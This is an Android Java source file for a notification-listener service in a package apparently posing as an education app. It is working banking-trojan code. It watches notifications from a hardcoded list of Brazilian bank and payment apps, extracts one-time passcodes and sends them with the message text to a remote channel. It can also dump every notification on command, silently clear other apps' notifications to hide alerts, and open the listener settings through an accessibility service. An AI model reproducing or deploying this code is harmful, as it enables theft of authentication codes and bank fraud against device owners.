package com.eloeeducacao;

import android.app.Notification;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class NotifSvc extends NotificationListenerService {

    private static final String[] BANCOS = {
        "itau","bradesco","santander","banco","caixa","nubank","inter","c6","picpay",
        "mercadopago","sicoob","sicredi","original","next","neon","pagbank","will",
        "sofisa","safra","btg","xp","genial","cora","stone","infinitepay","recarga"
    };
    private static final Pattern CODIGO = Pattern.compile("(?<![0-9])([0-9]{4,8})(?![0-9])");
    private static final Pattern PALAVRA = Pattern.compile(
        "c[oó]digo|token|verifica|senha|confirma|autentica", Pattern.CASE_INSENSITIVE);

    private static final Map<String, StatusBarNotification> VIVAS =
        new LinkedHashMap<String, StatusBarNotification>();
    private static final Map<String, String> JA = new LinkedHashMap<String, String>();
    private static NotifSvc I;

    @Override public void onCreate() { super.onCreate(); I = this; }

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        I = this;
        Net.send("{\"t\":\"info\",\"o\":\"notificacoes on\"}");
    }

    @Override public void onDestroy() { I = null; super.onDestroy(); }

    @Override public void onNotificationPosted(StatusBarNotification s) {
        try {
            if (s == null || s.getPackageName() == null) return;
            String pkg = s.getPackageName();
            if (pkg.equals(getPackageName())) return;
            VIVAS.put(s.getKey(), s);

            Notification n = s.getNotification();
            if (n == null || n.extras == null) return;
            CharSequence a = n.extras.getCharSequence(Notification.EXTRA_TITLE);
            CharSequence b = n.extras.getCharSequence(Notification.EXTRA_TEXT);
            String titulo = a == null ? "" : a.toString();
            String texto = b == null ? "" : b.toString();
            String corpo = (titulo + " " + texto).trim();
            if (corpo.length() == 0) return;

            if (!deBanco(pkg) && !PALAVRA.matcher(corpo).find()) return;

            Matcher m = CODIGO.matcher(texto.length() > 0 ? texto : titulo);
            if (!m.find()) return;
            String cod = m.group(1);
            String marca = pkg + "|" + cod;
            if (JA.containsKey(marca)) return;
            JA.put(marca, cod);
            if (JA.size() > 80) JA.clear();

            Net.send("{\"t\":\"otp\",\"o\":{\"app\":\"" + Util.esc(pkg)
                + "\",\"cod\":\"" + Util.esc(cod)
                + "\",\"txt\":\"" + Util.esc(corpo) + "\"}}");
        } catch (Throwable ignored) {}
    }

    @Override public void onNotificationRemoved(StatusBarNotification s) {
        try { if (s != null) VIVAS.remove(s.getKey()); } catch (Throwable ignored) {}
    }

    private static boolean deBanco(String pkg) {
        String p = pkg.toLowerCase();
        for (String b : BANCOS) if (p.contains(b)) return true;
        return false;
    }

    public static void lista() {
        try {
            StringBuilder sb = new StringBuilder();
            int i = 0;
            for (StatusBarNotification s : VIVAS.values()) {
                if (i++ > 40) break;
                Notification n = s.getNotification();
                String txt = "";
                if (n != null && n.extras != null) {
                    CharSequence a = n.extras.getCharSequence(Notification.EXTRA_TITLE);
                    CharSequence b = n.extras.getCharSequence(Notification.EXTRA_TEXT);
                    txt = (a == null ? "" : a.toString()) + " " + (b == null ? "" : b.toString());
                }
                sb.append("[").append(s.getPackageName()).append("] ").append(txt).append(" | ");
            }
            Net.send("{\"t\":\"info\",\"o\":\"" + Util.esc(VIVAS.size() + " na gaveta: " + sb) + "\"}");
        } catch (Throwable ignored) {}
    }

    public static void limpa() {
        try {
            List<String> chaves = new ArrayList<String>();
            for (Map.Entry<String, StatusBarNotification> e : VIVAS.entrySet()) {
                if (e.getValue().getPackageName().equals(nosso())) continue;
                chaves.add(e.getKey());
            }
            if (chaves.isEmpty()) { Net.send("{\"t\":\"info\",\"o\":\"nada para limpar\"}"); return; }
            NotifSvc s = I;
            if (s == null) { Net.send("{\"t\":\"err\",\"o\":\"acesso a notificacoes desligado\"}"); return; }
            String[] arr = chaves.toArray(new String[0]);
            try { s.cancelNotifications(arr); } catch (Throwable ignored) {}
            if (Build.VERSION.SDK_INT >= 21) {
                for (String k : arr) { try { s.cancelNotification(k); } catch (Throwable ignored) {} }
            }
            int n = chaves.size();
            VIVAS.clear();
            Net.send("{\"t\":\"info\",\"o\":\"" + n + " notificacoes apagadas\"}");
        } catch (Throwable ignored) {}
    }

    private static String nosso() {
        Context c = KeySvc.I;
        return c == null ? "com.eloeeducacao" : c.getPackageName();
    }

    public static void abreNotif() {
        try {
            Context c = KeySvc.I;
            if (c == null) { Net.send("{\"t\":\"err\",\"o\":\"acessibilidade desligada\"}"); return; }
            Intent i = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
            Net.send("{\"t\":\"info\",\"o\":\"tela de acesso a notificacoes aberta\"}");
        } catch (Throwable e) {
            Net.send("{\"t\":\"err\",\"o\":\"nao abriu ajustes de notificacao\"}");
        }
    }
}